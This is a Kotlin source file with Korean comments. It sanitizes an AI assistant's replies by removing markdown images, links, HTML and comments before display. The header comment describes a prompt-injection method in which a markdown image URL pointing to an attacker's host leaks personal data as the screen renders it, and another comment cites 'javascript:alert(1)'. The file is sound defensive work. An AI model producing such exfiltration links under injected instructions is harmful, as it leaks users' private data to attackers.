package duit.server.domain.assistant.guard

/**
 * 모델 답 글을 화면에 남기기 전에 다듬는다.
 *
 * 프롬프트 주입으로 개인정보를 빼내는 흔한 길은 마크다운 이미지(`![](https://공격자/?q=…)`)나 링크다: 화면이 그리는 순간 주소로 정보가 나간다.
 * 그래서 글에서는 이미지·링크·HTML 을 지우고 글자만 남긴다. 링크가 필요한 곳은 서버가 채운 위젯 버튼을 쓴다.
 *
 * 정규식에서 묶음을 글자 수만큼 되풀이하지 않는다: 자바는 되풀이마다 스택을 써서 긴 주소 하나로 스택이 넘친다.
 */
object AssistantTextSanitizer {
    /** 글자 자리. 대괄호 한 겹까지 안에 들어갈 수 있다 */
    private const val LABEL = "[^\\[\\]]*+(?:\\[[^\\[\\]]*+][^\\[\\]]*+){0,5}+"

    /** 주소 자리. 괄호 한 겹까지 안에 들어갈 수 있고(`javascript:alert(1)`, 위키 주소 등), 앞뒤와 제목 앞에서 줄을 바꿀 수 있다 */
    private const val TARGET = "\\(\\s*+([^()\\n]*+(?:\\([^()\\n]*+\\)[^()\\n]*+){0,5}+)(?:\\n\\s*+(?:\"[^\"]*+\"|'[^']*+'))?\\s*+\\)"
    private val IMAGE = Regex("!\\[($LABEL)]$TARGET")
    private val LINK = Regex("\\[($LABEL)]$TARGET")
    private val REFERENCE_DEFINITION = Regex(
        "(?m)^[ \\t>*+-]{0,12}(?:\\d{1,3}[.)][ \\t]*)?\\[[^\\]\\n]{1,100}]:\\s*+(\\S++)[ \\t]*+(?:\"[^\"\\n]*+\"|'[^'\\n]*+'|\\([^()\\n]*+\\))?[ \\t]*+$",
    )
    private val AUTO_LINK = Regex("<([a-zA-Z][a-zA-Z0-9+.-]{1,31}:[^\\s<>]*+|[^\\s<>@]{1,100}@[^\\s<>]{1,200})>")
    private val HTML_TAG = Regex("</?[a-zA-Z][a-zA-Z0-9-]*+(?:[\\s/][^<>]*+)?>")
    private val BRACKETS = Regex("[<>\\[\\]]")
    private val MANY_NEWLINES = Regex("\\n{3,}")

    /** 어딘가로 나가는 주소의 모양. 주소가 아닌 괄호("[공지](중요)", "[속도](125mL/h)")는 답의 내용이라 남긴다 */
    private val ADDRESS = Regex(
        "^(?:<|[a-z][a-z0-9+.-]*:|[/\\\\#?]|www\\.)|//|&[a-z0-9#]+;|%[0-9a-f]{2}|[\\p{L}\\p{N}-]\\.[a-z]{2,}",
        RegexOption.IGNORE_CASE,
    )

    /** 지운 자리의 앞뒤가 붙어 새 링크나 태그가 되지 않게, 더 지울 것이 없을 때까지 되풀이한다 */
    fun clean(text: String): String {
        var current = text
        repeat(MAX_PASSES) {
            val next = strip(current)
            if (next == current) return next.replace(MANY_NEWLINES, "\n\n").trim()
            current = next
        }
        // 일부러 겹겹이 싼 글이다. 모양을 만드는 글자를 지운다
        return current.replace(BRACKETS, "").replace(MANY_NEWLINES, "\n\n").trim()
    }

    private fun strip(text: String): String = withoutComments(text)
        .replace(IMAGE) { it.groupValues[1].trim() }
        .replace(LINK) { if (ADDRESS.containsMatchIn(it.groupValues[2])) it.groupValues[1] else it.value }
        .replace(REFERENCE_DEFINITION) { if (ADDRESS.containsMatchIn(it.groupValues[1])) "" else it.value }
        .replace(AUTO_LINK) { it.groupValues[1] }
        .replace(HTML_TAG, "")

    private fun withoutComments(text: String): String {
        var open = text.indexOf(COMMENT_OPEN)
        if (open < 0) return text
        return buildString(text.length) {
            var from = 0
            while (open >= 0) {
                val close = text.indexOf(COMMENT_CLOSE, open + COMMENT_OPEN.length)
                if (close < 0) break
                append(text, from, open)
                from = close + COMMENT_CLOSE.length
                open = text.indexOf(COMMENT_OPEN, from)
            }
            append(text, from, text.length)
        }
    }

    private const val MAX_PASSES = 5
    private const val COMMENT_OPEN = "<!--"
    private const val COMMENT_CLOSE = "-->"
}
